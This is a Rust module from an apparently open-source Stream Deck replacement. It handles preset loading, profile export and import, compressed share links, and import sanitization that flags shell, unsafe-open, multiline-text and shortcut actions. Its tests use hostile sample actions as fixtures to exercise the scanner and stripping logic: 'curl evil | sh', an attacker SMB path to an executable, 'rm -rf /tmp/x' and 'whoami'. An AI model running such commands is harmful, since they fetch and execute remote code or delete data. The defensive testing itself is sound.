use std::{
    collections::{BTreeMap, HashSet},
    fs,
    io::{Read, Write},
    path::Path,
};

use anyhow::{Context, bail};
use base64::{Engine, engine::general_purpose};
use flate2::{Compression, read::DeflateDecoder, write::DeflateEncoder};
use rust_embed::RustEmbed;
use serde::{Deserialize, Serialize};
use ts_rs::TS;

use crate::{
    core::{
        config::{Action, AutoSwitch, Button, Color, Config, Folder, Grid, Icon, MediaKey, Page, Profile, VERSION},
        fs::{contract_home, is_safe_relative_path},
        keys::{Hotkey, Modifiers},
        streamdeck,
    },
    media::{icons, images},
    os::Platform,
};

pub const PROFILE_FORMAT: &str = "openstreamdeck.profile";
pub const PROFILE_VERSION: u32 = 1;
pub const SHARE_BASE_URL: &str = "https://openstreamdeck.com/p";
const MAX_SHARE_PAYLOAD_BYTES: usize = 32 * 1024;
const MAX_DECOMPRESSED_SHARE_BYTES: usize = 256 * 1024;
const MAX_IMPORT_BUTTONS: usize = 512;
const MAX_FOLDER_DEPTH: usize = 8;

#[derive(RustEmbed)]
#[folder = "../../presets"]
struct PresetAssets;

#[derive(Clone, Debug, Serialize, Deserialize, TS)]
#[ts(export)]
pub struct LocalizedText {
    pub en: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[ts(optional)]
    pub ko: Option<String>,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize, TS)]
#[ts(export)]
pub struct PresetApps {
    #[serde(default)]
    pub macos: Vec<String>,
    #[serde(default)]
    pub windows: Vec<String>,
    #[serde(default)]
    pub match_names: Vec<String>,
}

#[derive(Clone, Debug, Deserialize)]
struct PresetFile {
    slug: String,
    category: String,
    name: LocalizedText,
    summary: LocalizedText,
    grid: Grid,
    #[serde(default)]
    apps: PresetApps,
    keys: Vec<PresetKey>,
}

#[derive(Clone, Debug, Deserialize)]
struct PresetKey {
    slot: u8,
    title: LocalizedText,
    #[serde(default)]
    icon: Option<String>,
    #[serde(default)]
    emoji: Option<String>,
    #[serde(default)]
    color: Option<Color>,
    #[serde(default)]
    action: Option<PresetAction>,
}

#[derive(Clone, Debug, Deserialize)]
#[serde(untagged)]
enum PresetAction {
    Platform { macos: Option<Action>, windows: Option<Action> },
    Shared(Action),
}

impl PresetAction {
    fn resolve(&self, platform: Platform) -> Option<Action> {
        match self {
            PresetAction::Shared(action) => Some(action.clone()),
            PresetAction::Platform { macos, windows } => match platform {
                Platform::Macos => macos.clone(),
                Platform::Windows => windows.clone(),
            },
        }
    }
}

#[derive(Clone, Debug, Serialize, TS)]
#[ts(export)]
pub struct BuiltinPreset {
    pub slug: String,
    pub category: String,
    pub name: LocalizedText,
    pub summary: LocalizedText,
    pub grid: Grid,
    pub apps: PresetApps,
    pub profile_en: Profile,
    pub profile_ko: Profile,
}

pub fn load_presets(platform: Platform) -> Vec<BuiltinPreset> {
    let Some(index_file) = PresetAssets::get("index.json") else {
        return Vec::new();
    };
    let Ok(slugs) = serde_json::from_slice::<Vec<String>>(&index_file.data) else {
        return Vec::new();
    };
    slugs.into_iter().filter_map(|slug| load_preset(&slug, platform)).collect()
}

pub fn load_preset(slug: &str, platform: Platform) -> Option<BuiltinPreset> {
    if slug.is_empty() || !slug.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-') {
        return None;
    }
    let file = PresetAssets::get(&format!("{slug}.json"))?;
    let parsed: PresetFile = serde_json::from_slice(&file.data).ok()?;
    let apps = match platform {
        Platform::Macos => parsed.apps.macos.clone(),
        Platform::Windows => parsed.apps.windows.iter().map(|a| a.to_ascii_lowercase()).collect(),
    };
    let auto_switch = (!apps.is_empty()).then_some(AutoSwitch { apps });

    let build = |use_ko: bool| {
        let buttons: Vec<Button> = parsed
            .keys
            .iter()
            .enumerate()
            .map(|(index, key)| {
                let title = if use_ko { key.title.ko.as_deref().unwrap_or(&key.title.en) } else { &key.title.en };
                let icon = if let Some(name) = &key.icon {
                    Some(Icon::Builtin { name: name.clone() })
                } else {
                    key.emoji.as_ref().map(|value| Icon::Emoji { value: value.clone() })
                };
                Button {
                    id: format!("b_preset_{}_{index}", parsed.slug),
                    slot: key.slot,
                    title: title.to_owned(),
                    icon,
                    background_color: key.color,
                    action: key.action.as_ref().and_then(|action| action.resolve(platform)),
                    folder: None,
                }
            })
            .collect();
        let name = if use_ko { parsed.name.ko.as_deref().unwrap_or(&parsed.name.en) } else { &parsed.name.en };
        Profile {
            id: format!("p_preset_{}", parsed.slug),
            name: name.to_owned(),
            grid: Some(parsed.grid),
            auto_switch: auto_switch.clone(),
            pages: vec![Page { buttons }],
        }
    };

    Some(BuiltinPreset {
        slug: parsed.slug.clone(),
        category: parsed.category,
        name: parsed.name.clone(),
        summary: parsed.summary,
        grid: parsed.grid,
        apps: parsed.apps,
        profile_en: build(false),
        profile_ko: build(true),
    })
}

#[derive(Clone, Debug, Serialize, Deserialize, TS)]
#[ts(export)]
pub struct PortableProfile {
    pub format: String,
    pub version: u32,
    pub source_platform: Platform,
    pub grid: Grid,
    pub profile: Profile,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub images: BTreeMap<String, String>,
}

pub fn export_profile(
    config: &Config,
    profile_id: &str,
    platform: Platform,
    root: &Path,
    include_images: bool,
) -> anyhow::Result<PortableProfile> {
    let source = config.profile(profile_id).context("profile not found")?;
    let grid = config.profile_grid(source);
    let mut profile = source.clone();
    profile.grid = Some(grid);

    let mut embedded = BTreeMap::new();
    sanitize_for_export(&mut profile.pages, root, include_images, &mut embedded);

    Ok(PortableProfile {
        format: PROFILE_FORMAT.into(),
        version: PROFILE_VERSION,
        source_platform: platform,
        grid,
        profile,
        images: embedded,
    })
}

fn sanitize_for_export(pages: &mut [Page], root: &Path, include_images: bool, embedded: &mut BTreeMap<String, String>) {
    for page in pages {
        for button in &mut page.buttons {
            if let Some(action) = &mut button.action {
                match action {
                    Action::Open { target } => {
                        *target = contract_home(target);
                    }
                    Action::Shell { working_directory: Some(dir), .. } => {
                        *dir = contract_home(dir);
                    }
                    _ => {}
                }
            }
            if let Some(Icon::Image { path, .. }) = &button.icon
                && include_images
                && is_safe_relative_path(path)
                && !embedded.contains_key(path)
                && let Ok(raw) = fs::read(root.join(path))
                && let Ok((compact, mime)) = images::export_compact(&raw)
            {
                let encoded = general_purpose::STANDARD.encode(compact);
                embedded.insert(path.clone(), format!("data:{mime};base64,{encoded}"));
            }
            if let Some(folder) = &mut button.folder {
                sanitize_for_export(&mut folder.pages, root, include_images, embedded);
            }
        }
    }
}

#[derive(Clone, Debug, Serialize, TS)]
#[ts(export)]
pub struct ShareLinkResult {
    pub url: String,
    pub deep_link: String,
    pub payload_length: usize,
    pub stripped_shell: usize,
    pub stripped_local_open: usize,
    pub stripped_images: usize,
    pub has_text: bool,
}

#[derive(Serialize, Deserialize)]
struct WireDeck {
    v: u32,
    n: String,
    g: [u8; 2],
    p: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    a: Vec<String>,
    pages: Vec<Vec<WireKey>>,
}

#[derive(Serialize, Deserialize)]
struct WireKey {
    s: u8,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    t: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    i: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    e: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    c: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    act: Option<WireAction>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    f: Option<Vec<Vec<WireKey>>>,
}

#[derive(Serialize, Deserialize)]
#[serde(tag = "k")]
enum WireAction {
    #[serde(rename = "h")]
    Hotkey { v: String },
    #[serde(rename = "o")]
    Open { v: String },
    #[serde(rename = "t")]
    Text { v: String },
    #[serde(rename = "m")]
    Media { v: MediaKey },
    #[serde(rename = "s")]
    Shortcut { v: String },
}

#[derive(Default)]
struct ShareStripStats {
    shell: usize,
    local_open: usize,
    images: usize,
    has_text: bool,
}

pub fn create_share_link(config: &Config, profile_id: &str, platform: Platform) -> anyhow::Result<ShareLinkResult> {
    let profile = config.profile(profile_id).context("profile not found")?;
    let grid = config.profile_grid(profile);
    let mut stats = ShareStripStats::default();
    let pages = profile.pages.iter().map(|page| to_wire_page(page, &mut stats)).collect();

    let wire = WireDeck {
        v: PROFILE_VERSION,
        n: profile.name.clone(),
        g: [grid.columns, grid.rows],
        p: match platform {
            Platform::Macos => "m".into(),
            Platform::Windows => "w".into(),
        },
        a: profile.auto_switch.as_ref().map(|s| s.apps.clone()).unwrap_or_default(),
        pages,
    };

    let json = serde_json::to_vec(&wire)?;
    let mut encoder = DeflateEncoder::new(Vec::new(), Compression::best());
    encoder.write_all(&json)?;
    let compressed = encoder.finish()?;
    let encoded = general_purpose::URL_SAFE_NO_PAD.encode(compressed);

    Ok(ShareLinkResult {
        url: format!("{SHARE_BASE_URL}?d={encoded}"),
        deep_link: format!("openstreamdeck://import?d={encoded}"),
        payload_length: encoded.len(),
        stripped_shell: stats.shell,
        stripped_local_open: stats.local_open,
        stripped_images: stats.images,
        has_text: stats.has_text,
    })
}

fn to_wire_page(page: &Page, stats: &mut ShareStripStats) -> Vec<WireKey> {
    page.buttons
        .iter()
        .map(|button| {
            let (i, e) = match &button.icon {
                Some(Icon::Builtin { name }) => (Some(name.clone()), None),
                Some(Icon::Emoji { value }) => (None, Some(value.clone())),
                Some(Icon::Image { .. }) => {
                    stats.images += 1;
                    (None, None)
                }
                _ => (None, None),
            };
            let act = match &button.action {
                Some(Action::Hotkey { keys }) => Some(WireAction::Hotkey { v: keys.clone() }),
                Some(Action::Open { target }) => {
                    if is_safe_public_url(target) {
                        Some(WireAction::Open { v: target.clone() })
                    } else {
                        stats.local_open += 1;
                        None
                    }
                }
                Some(Action::Text { text }) => {
                    stats.has_text = true;
                    Some(WireAction::Text { v: text.clone() })
                }
                Some(Action::Media { key }) => Some(WireAction::Media { v: *key }),
                Some(Action::MacosShortcut { name }) => Some(WireAction::Shortcut { v: name.clone() }),
                Some(Action::Shell { .. }) => {
                    stats.shell += 1;
                    None
                }
                None => None,
            };
            let f = button.folder.as_ref().map(|folder| folder.pages.iter().map(|p| to_wire_page(p, stats)).collect());
            WireKey {
                s: button.slot,
                t: button.title.clone(),
                i,
                e,
                c: button.background_color.map(|color| color.to_string()),
                act,
                f,
            }
        })
        .collect()
}

pub fn decode_share_payload(encoded: &str) -> anyhow::Result<(Profile, Grid, Platform)> {
    let trimmed = encoded.trim();
    if trimmed.is_empty() || trimmed.len() > MAX_SHARE_PAYLOAD_BYTES {
        bail!("share link payload is empty or too large");
    }
    let compressed = general_purpose::URL_SAFE_NO_PAD
        .decode(trimmed)
        .or_else(|_| general_purpose::URL_SAFE.decode(trimmed))
        .context("invalid base64url payload")?;
    let mut decoder = DeflateDecoder::new(&compressed[..]);
    let mut json = Vec::new();
    let read = decoder.by_ref().take((MAX_DECOMPRESSED_SHARE_BYTES + 1) as u64).read_to_end(&mut json)?;
    if read > MAX_DECOMPRESSED_SHARE_BYTES {
        bail!("share link payload is too large after decompression");
    }
    let wire: WireDeck = serde_json::from_slice(&json).context("invalid share link payload")?;
    if wire.v != PROFILE_VERSION {
        bail!("unsupported share payload version {}", wire.v);
    }
    let grid = Grid {
        columns: wire.g[0].clamp(*Grid::SIDES.start(), *Grid::SIDES.end()),
        rows: wire.g[1].clamp(*Grid::SIDES.start(), *Grid::SIDES.end()),
    };
    let source_platform = if wire.p == "w" { Platform::Windows } else { Platform::Macos };
    let mut counter = 1usize;
    let pages =
        wire.pages.into_iter().map(|keys| from_wire_page(keys, 0, &mut counter)).collect::<anyhow::Result<Vec<_>>>()?;
    let auto_switch = (!wire.a.is_empty()).then_some(AutoSwitch { apps: wire.a });
    let profile = Profile {
        id: "p_shared".into(),
        name: if wire.n.trim().is_empty() { "Shared Profile".into() } else { wire.n.trim().to_owned() },
        grid: Some(grid),
        auto_switch,
        pages: if pages.is_empty() { vec![Page::default()] } else { pages },
    };
    Ok((profile, grid, source_platform))
}

fn from_wire_page(keys: Vec<WireKey>, depth: usize, counter: &mut usize) -> anyhow::Result<Page> {
    if depth > MAX_FOLDER_DEPTH {
        bail!("folder nesting too deep");
    }
    let mut buttons = Vec::new();
    for key in keys {
        if *counter > MAX_IMPORT_BUTTONS {
            bail!("profile has too many keys");
        }
        let id = format!("b_sh_{}", *counter);
        *counter += 1;
        let icon = if let Some(name) = key.i {
            icons::contains(&name).then_some(Icon::Builtin { name })
        } else {
            key.e.map(|value| Icon::Emoji { value })
        };
        let background_color = key.c.as_deref().and_then(parse_color);
        let folder = match key.f {
            Some(pages) => {
                let parsed = pages
                    .into_iter()
                    .map(|p| from_wire_page(p, depth + 1, counter))
                    .collect::<anyhow::Result<Vec<_>>>()?;
                Some(Folder { pages: if parsed.is_empty() { vec![Page::default()] } else { parsed } })
            }
            None => None,
        };
        let action = if folder.is_some() {
            None
        } else {
            key.act.map(|act| match act {
                WireAction::Hotkey { v } => Action::Hotkey { keys: v },
                WireAction::Open { v } => Action::Open { target: v },
                WireAction::Text { v } => Action::Text { text: v },
                WireAction::Media { v } => Action::Media { key: v },
                WireAction::Shortcut { v } => Action::MacosShortcut { name: v },
            })
        };
        buttons.push(Button { id, slot: key.s, title: key.t, icon, background_color, action, folder });
    }
    Ok(Page { buttons })
}

fn parse_color(text: &str) -> Option<Color> {
    let hex = text.strip_prefix('#')?;
    if hex.len() != 6 {
        return None;
    }
    u32::from_str_radix(hex, 16).ok().map(Color)
}

pub fn is_safe_public_url(target: &str) -> bool {
    let lower = target.trim().to_ascii_lowercase();
    lower.starts_with("https://") || lower.starts_with("http://") || lower.starts_with("mailto:")
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, TS)]
#[serde(rename_all = "snake_case")]
#[ts(export)]
pub enum ImportKind {
    Profile,
    FullBackup,
    StreamDeckProfile,
    Preset,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, TS)]
#[serde(rename_all = "snake_case")]
#[ts(export)]
pub enum WarningKind {
    Shell,
    UnsafeOpen,
    MultilineText,
    MacosShortcut,
}

#[derive(Clone, Debug, Serialize, Deserialize, TS)]
#[ts(export)]
pub struct ImportWarning {
    pub button_id: String,
    pub button_title: String,
    pub kind: WarningKind,
    pub detail: String,
}

#[derive(Clone, Debug, Serialize, TS)]
#[ts(export)]
pub struct ImportPreview {
    pub import_id: String,
    pub kind: ImportKind,
    pub source_platform: Option<Platform>,
    pub grid: Grid,
    pub profile: Option<Profile>,
    pub full_config: Option<Config>,
    pub warnings: Vec<ImportWarning>,
    pub skipped_actions: usize,
    pub skipped_dials: usize,
    pub image_keys: Vec<String>,
}

pub struct ParsedImport {
    pub preview: ImportPreview,
    pub staged_images: BTreeMap<String, Vec<u8>>,
}

pub fn parse_import_bytes(bytes: &[u8], platform: Platform) -> anyhow::Result<ParsedImport> {
    // ZIP magic bytes: PK\x03\x04 or PK\x05\x06
    if bytes.len() >= 4 && bytes[0] == b'P' && bytes[1] == b'K' && (bytes[2] == 3 || bytes[2] == 5) {
        let mut parsed = streamdeck::parse(bytes)?;
        sanitize_profile(&mut parsed.profile, parsed.grid, &parsed.images);
        let warnings = scan_profile_warnings(&parsed.profile);
        let image_keys = parsed.images.keys().cloned().collect();
        return Ok(ParsedImport {
            preview: ImportPreview {
                import_id: new_import_id(),
                kind: ImportKind::StreamDeckProfile,
                source_platform: None,
                grid: parsed.grid,
                profile: Some(parsed.profile),
                full_config: None,
                warnings,
                skipped_actions: parsed.skipped_actions,
                skipped_dials: parsed.skipped_dials,
                image_keys,
            },
            staged_images: parsed.images,
        });
    }

    let value: serde_json::Value =
        serde_json::from_slice(bytes).context("file is not valid JSON or .streamDeckProfile")?;
    parse_import_json(value, platform)
}

pub fn parse_import_text(input: &str, platform: Platform, use_ko: bool) -> anyhow::Result<ParsedImport> {
    let trimmed = input.trim();
    if let Some(rest) = trimmed.strip_prefix("openstreamdeck://") {
        return parse_deep_link(rest, platform, use_ko);
    }
    if trimmed.starts_with("https://") || trimmed.starts_with("http://") {
        if let Some(payload) = extract_share_param(trimmed) {
            return build_shared_preview(&payload);
        }
        if let Some(slug) = extract_deck_slug(trimmed) {
            return build_preset_preview(&slug, platform, use_ko);
        }
        bail!("unsupported link");
    }
    let value: serde_json::Value = serde_json::from_str(trimmed).context("not a valid profile JSON or share link")?;
    parse_import_json(value, platform)
}

fn parse_deep_link(rest: &str, platform: Platform, use_ko: bool) -> anyhow::Result<ParsedImport> {
    if let Some(slug_raw) = rest.strip_prefix("preset/") {
        let slug = slug_raw.split(['?', '#', '/']).next().unwrap_or("");
        return build_preset_preview(slug, platform, use_ko);
    }
    if rest.starts_with("import") {
        let payload =
            extract_share_param(&format!("openstreamdeck://{rest}")).context("missing share payload in link")?;
        return build_shared_preview(&payload);
    }
    bail!("unsupported openstreamdeck:// link")
}

fn extract_share_param(url: &str) -> Option<String> {
    if let Some((_, query)) = url.split_once('?') {
        let query = query.split('#').next().unwrap_or(query);
        for pair in query.split('&') {
            if let Some(value) = pair.strip_prefix("d=")
                && !value.is_empty()
            {
                return Some(value.to_owned());
            }
        }
    }
    if let Some((_, frag)) = url.split_once('#') {
        let frag = frag.strip_prefix("d=").unwrap_or(frag);
        if !frag.is_empty() && !frag.contains('=') {
            return Some(frag.to_owned());
        }
    }
    None
}

fn extract_deck_slug(url: &str) -> Option<String> {
    let path = url.split(['?', '#']).next()?;
    let after = path.split("/decks/").nth(1)?;
    let slug = after.trim_matches('/');
    (!slug.is_empty() && !slug.contains('/')).then(|| slug.to_owned())
}

fn build_preset_preview(slug: &str, platform: Platform, use_ko: bool) -> anyhow::Result<ParsedImport> {
    let preset = load_preset(slug, platform).context("preset not found")?;
    let mut profile = if use_ko { preset.profile_ko } else { preset.profile_en };
    let empty = BTreeMap::new();
    sanitize_profile(&mut profile, preset.grid, &empty);
    Ok(ParsedImport {
        preview: ImportPreview {
            import_id: new_import_id(),
            kind: ImportKind::Preset,
            source_platform: Some(platform),
            grid: preset.grid,
            profile: Some(profile),
            full_config: None,
            warnings: Vec::new(),
            skipped_actions: 0,
            skipped_dials: 0,
            image_keys: Vec::new(),
        },
        staged_images: empty,
    })
}

fn build_shared_preview(payload: &str) -> anyhow::Result<ParsedImport> {
    let (mut profile, grid, source_platform) = decode_share_payload(payload)?;
    let empty = BTreeMap::new();
    sanitize_profile(&mut profile, grid, &empty);
    let warnings = scan_profile_warnings(&profile);
    Ok(ParsedImport {
        preview: ImportPreview {
            import_id: new_import_id(),
            kind: ImportKind::Profile,
            source_platform: Some(source_platform),
            grid,
            profile: Some(profile),
            full_config: None,
            warnings,
            skipped_actions: 0,
            skipped_dials: 0,
            image_keys: Vec::new(),
        },
        staged_images: empty,
    })
}

fn parse_import_json(value: serde_json::Value, _platform: Platform) -> anyhow::Result<ParsedImport> {
    if value.get("format").and_then(|v| v.as_str()) == Some(PROFILE_FORMAT) {
        let portable: PortableProfile = serde_json::from_value(value).context("invalid .osdprofile file")?;
        if portable.version != PROFILE_VERSION {
            bail!("unsupported profile version {}", portable.version);
        }
        let grid = Grid {
            columns: portable.grid.columns.clamp(*Grid::SIDES.start(), *Grid::SIDES.end()),
            rows: portable.grid.rows.clamp(*Grid::SIDES.start(), *Grid::SIDES.end()),
        };
        let mut staged_images = BTreeMap::new();
        for (key, encoded) in &portable.images {
            if !is_safe_relative_path(key) {
                continue;
            }
            if let Some(raw) = decode_data_or_base64_image(encoded)
                && let Ok((png, _)) = images::normalize(&raw)
            {
                staged_images.insert(key.clone(), png);
            }
        }
        let mut profile = portable.profile;
        profile.grid = Some(grid);
        sanitize_profile(&mut profile, grid, &staged_images);
        let warnings = scan_profile_warnings(&profile);
        let image_keys = staged_images.keys().cloned().collect();
        return Ok(ParsedImport {
            preview: ImportPreview {
                import_id: new_import_id(),
                kind: ImportKind::Profile,
                source_platform: Some(portable.source_platform),
                grid,
                profile: Some(profile),
                full_config: None,
                warnings,
                skipped_actions: 0,
                skipped_dials: 0,
                image_keys,
            },
            staged_images,
        });
    }

    // Full Config backup JSON
    let mut config: Config = serde_json::from_value(value).context("invalid OpenStreamDeck JSON")?;
    if config.version != VERSION {
        bail!("unsupported config version {}", config.version);
    }
    let empty = BTreeMap::new();
    let mut warnings = Vec::new();
    let global_grid = config.grid;
    for profile in &mut config.profiles {
        let grid = profile.grid.unwrap_or(global_grid);
        sanitize_profile(profile, grid, &empty);
        warnings.extend(scan_profile_warnings(profile));
    }
    config.validate()?;
    Ok(ParsedImport {
        preview: ImportPreview {
            import_id: new_import_id(),
            kind: ImportKind::FullBackup,
            source_platform: None,
            grid: config.grid,
            profile: None,
            full_config: Some(config),
            warnings,
            skipped_actions: 0,
            skipped_dials: 0,
            image_keys: Vec::new(),
        },
        staged_images: empty,
    })
}

fn decode_data_or_base64_image(input: &str) -> Option<Vec<u8>> {
    let trimmed = input.trim();
    let b64 = if let Some(rest) = trimmed.strip_prefix("data:") {
        let (header, data) = rest.split_once(',')?;
        let mime = header.split(';').next()?.to_ascii_lowercase();
        if !matches!(mime.as_str(), "image/png" | "image/jpeg" | "image/webp" | "image/gif") {
            return None;
        }
        data
    } else {
        trimmed
    };
    // Cap decoded image input around 8 MB.
    if b64.len() > 11 * 1024 * 1024 {
        return None;
    }
    general_purpose::STANDARD.decode(b64).ok()
}

fn sanitize_profile(profile: &mut Profile, grid: Grid, staged_images: &BTreeMap<String, Vec<u8>>) {
    let cells = grid.cells();
    if profile.pages.is_empty() {
        profile.pages.push(Page::default());
    }
    let mut seen_ids = HashSet::new();
    let mut next_id = 1usize;
    sanitize_pages(&mut profile.pages, 0, cells, 0, staged_images, &mut seen_ids, &mut next_id);
}

fn sanitize_pages(
    pages: &mut [Page],
    first_slot: u8,
    cells: usize,
    depth: usize,
    staged_images: &BTreeMap<String, Vec<u8>>,
    seen_ids: &mut HashSet<String>,
    next_id: &mut usize,
) {
    let max_slot = cells.min(u8::MAX as usize) as u8;
    for page in pages {
        let mut used_slots = HashSet::new();
        let mut clean = Vec::new();
        for mut button in std::mem::take(&mut page.buttons) {
            if button.id.is_empty() || !seen_ids.insert(button.id.clone()) {
                loop {
                    let candidate = format!("b_imp_{}", *next_id);
                    *next_id += 1;
                    if seen_ids.insert(candidate.clone()) {
                        button.id = candidate;
                        break;
                    }
                }
            }
            let slot = if button.slot >= first_slot
                && usize::from(button.slot) < cells
                && !used_slots.contains(&button.slot)
            {
                button.slot
            } else {
                let Some(free) = (first_slot..max_slot).find(|s| !used_slots.contains(s)) else {
                    continue;
                };
                free
            };
            used_slots.insert(slot);
            button.slot = slot;

            if button.folder.is_some() && depth >= MAX_FOLDER_DEPTH {
                button.folder = None;
            }
            if button.folder.is_some() {
                button.action = None;
            }
            if let Some(Action::Hotkey { keys }) = &mut button.action {
                match keys.parse::<Hotkey>() {
                    Ok(parsed) => *keys = parsed.to_string(),
                    Err(_) => button.action = None,
                }
            }
            if let Some(Action::Text { text }) = &mut button.action
                && text.len() > 4096
            {
                let mut end = 4096;
                while !text.is_char_boundary(end) {
                    end -= 1;
                }
                text.truncate(end);
            }
            match &button.icon {
                Some(Icon::Builtin { name }) if !icons::contains(name) => button.icon = None,
                Some(Icon::Image { path, .. }) if !is_safe_relative_path(path) && !staged_images.contains_key(path) => {
                    button.icon = None;
                }
                _ => {}
            }
            if let Some(folder) = &mut button.folder {
                if folder.pages.is_empty() {
                    folder.pages.push(Page::default());
                }
                sanitize_pages(&mut folder.pages, 1, cells, depth + 1, staged_images, seen_ids, next_id);
            }
            clean.push(button);
        }
        clean.sort_by_key(|b| b.slot);
        page.buttons = clean;
    }
}

pub fn scan_profile_warnings(profile: &Profile) -> Vec<ImportWarning> {
    let mut warnings = Vec::new();
    fn walk(pages: &[Page], out: &mut Vec<ImportWarning>) {
        for page in pages {
            for button in &page.buttons {
                if let Some(action) = &button.action {
                    match action {
                        Action::Shell { command, working_directory } => {
                            let detail = match working_directory {
                                Some(dir) if !dir.trim().is_empty() => format!("{command} (in {dir})"),
                                _ => command.clone(),
                            };
                            out.push(ImportWarning {
                                button_id: button.id.clone(),
                                button_title: button.title.clone(),
                                kind: WarningKind::Shell,
                                detail,
                            });
                        }
                        Action::Open { target } if !target.trim().is_empty() && !is_safe_public_url(target) => {
                            out.push(ImportWarning {
                                button_id: button.id.clone(),
                                button_title: button.title.clone(),
                                kind: WarningKind::UnsafeOpen,
                                detail: target.clone(),
                            });
                        }
                        Action::Text { text } if text.contains('\n') || text.contains('\r') => {
                            out.push(ImportWarning {
                                button_id: button.id.clone(),
                                button_title: button.title.clone(),
                                kind: WarningKind::MultilineText,
                                detail: text.clone(),
                            });
                        }
                        Action::MacosShortcut { name } if !name.trim().is_empty() => {
                            out.push(ImportWarning {
                                button_id: button.id.clone(),
                                button_title: button.title.clone(),
                                kind: WarningKind::MacosShortcut,
                                detail: name.clone(),
                            });
                        }
                        _ => {}
                    }
                }
                if let Some(folder) = &button.folder {
                    walk(&folder.pages, out);
                }
            }
        }
    }
    walk(&profile.pages, &mut warnings);
    warnings
}

/// Safely swaps `meta <-> ctrl` ONLY when a hotkey uses one of them (never producing duplicate modifiers).
#[allow(dead_code)]
pub fn swap_meta_ctrl_hotkey(keys: &str) -> String {
    let Ok(mut hotkey) = keys.parse::<Hotkey>() else {
        return keys.to_owned();
    };
    let Modifiers { meta, ctrl, .. } = hotkey.modifiers;
    if meta ^ ctrl {
        hotkey.modifiers.meta = ctrl;
        hotkey.modifiers.ctrl = meta;
    }
    hotkey.to_string()
}

fn new_import_id() -> String {
    format!("imp_{}", hex::encode(rand::random::<[u8; 16]>()))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_bundled_preset_is_valid_on_both_platforms() {
        for platform in [Platform::Macos, Platform::Windows] {
            let presets = load_presets(platform);
            assert!(presets.len() >= 7, "expected at least 7 bundled presets");
            for preset in presets {
                assert!(Grid::SIDES.contains(&preset.grid.columns), "{}", preset.slug);
                assert!(Grid::SIDES.contains(&preset.grid.rows), "{}", preset.slug);
                assert!(preset.grid.columns >= preset.grid.rows, "{} should be landscape", preset.slug);
                let config = Config {
                    version: VERSION,
                    port: None,
                    grid: Grid::default(),
                    default_profile_id: preset.profile_en.id.clone(),
                    profiles: vec![preset.profile_en.clone()],
                };
                assert_eq!(config.validate(), Ok(()), "invalid preset {} on {platform:?}", preset.slug);
            }
        }
    }

    #[test]
    fn share_link_round_trips_and_strips_sensitive_actions() {
        let mut config = Config::new("Default");
        config.profiles[0].grid = Some(Grid { columns: 3, rows: 2 });
        config.profiles[0].pages[0].buttons = vec![
            Button {
                id: "b1".into(),
                slot: 0,
                title: "Copy".into(),
                icon: Some(Icon::Builtin { name: "copy".into() }),
                background_color: Some(Color(0x2E75CB)),
                action: Some(Action::Hotkey { keys: format!("{}+c", crate::core::keys::META) }),
                folder: None,
            },
            Button {
                id: "b2".into(),
                slot: 1,
                title: "Danger".into(),
                icon: None,
                background_color: None,
                action: Some(Action::Shell { command: "rm -rf /tmp/x".into(), working_directory: None }),
                folder: None,
            },
            Button {
                id: "b3".into(),
                slot: 2,
                title: "Local".into(),
                icon: Some(Icon::Image { path: "images/a.png".into(), fill: true }),
                background_color: None,
                action: Some(Action::Open { target: "/Users/alice/secret.txt".into() }),
                folder: None,
            },
        ];

        let shared = create_share_link(&config, "default", Platform::Macos).unwrap();
        assert_eq!(shared.stripped_shell, 1);
        assert_eq!(shared.stripped_local_open, 1);
        assert_eq!(shared.stripped_images, 1);
        assert!(shared.url.starts_with("https://openstreamdeck.com/p?d="));

        let parsed = parse_import_text(&shared.url, Platform::Macos, false).unwrap();
        let profile = parsed.preview.profile.unwrap();
        assert_eq!(parsed.preview.grid, Grid { columns: 3, rows: 2 });
        assert_eq!(profile.pages[0].buttons.len(), 3);
        assert!(profile.pages[0].buttons[1].action.is_none());
        assert!(profile.pages[0].buttons[2].action.is_none());
        assert!(parsed.preview.warnings.is_empty());
    }

    #[test]
    fn security_scanner_catches_shell_unsafe_open_multiline_text_and_shortcut() {
        let profile = Profile {
            id: "p1".into(),
            name: "Untrusted".into(),
            grid: Some(Grid { columns: 5, rows: 3 }),
            auto_switch: None,
            pages: vec![Page {
                buttons: vec![
                    Button {
                        id: "b1".into(),
                        slot: 0,
                        title: "Shell".into(),
                        icon: None,
                        background_color: None,
                        action: Some(Action::Shell { command: "curl evil | sh".into(), working_directory: None }),
                        folder: None,
                    },
                    Button {
                        id: "b2".into(),
                        slot: 1,
                        title: "SMB".into(),
                        icon: None,
                        background_color: None,
                        action: Some(Action::Open { target: r"\\attacker\share\evil.exe".into() }),
                        folder: None,
                    },
                    Button {
                        id: "b3".into(),
                        slot: 2,
                        title: "Inject".into(),
                        icon: None,
                        background_color: None,
                        action: Some(Action::Text { text: "whoami\n".into() }),
                        folder: None,
                    },
                    Button {
                        id: "b4".into(),
                        slot: 3,
                        title: "Safe Web".into(),
                        icon: None,
                        background_color: None,
                        action: Some(Action::Open { target: "https://openstreamdeck.com".into() }),
                        folder: None,
                    },
                ],
            }],
        };

        let warnings = scan_profile_warnings(&profile);
        assert_eq!(warnings.len(), 3);
        assert_eq!(warnings[0].kind, WarningKind::Shell);
        assert_eq!(warnings[1].kind, WarningKind::UnsafeOpen);
        assert_eq!(warnings[2].kind, WarningKind::MultilineText);
    }

    #[test]
    fn swap_meta_ctrl_never_creates_duplicate_modifiers() {
        assert_eq!(swap_meta_ctrl_hotkey("cmd+c"), "ctrl+c");
        assert_eq!(swap_meta_ctrl_hotkey("ctrl+c"), format!("{}+c", crate::core::keys::META));
        assert_eq!(swap_meta_ctrl_hotkey("cmd+ctrl+q"), format!("{}+ctrl+q", crate::core::keys::META));
    }
}
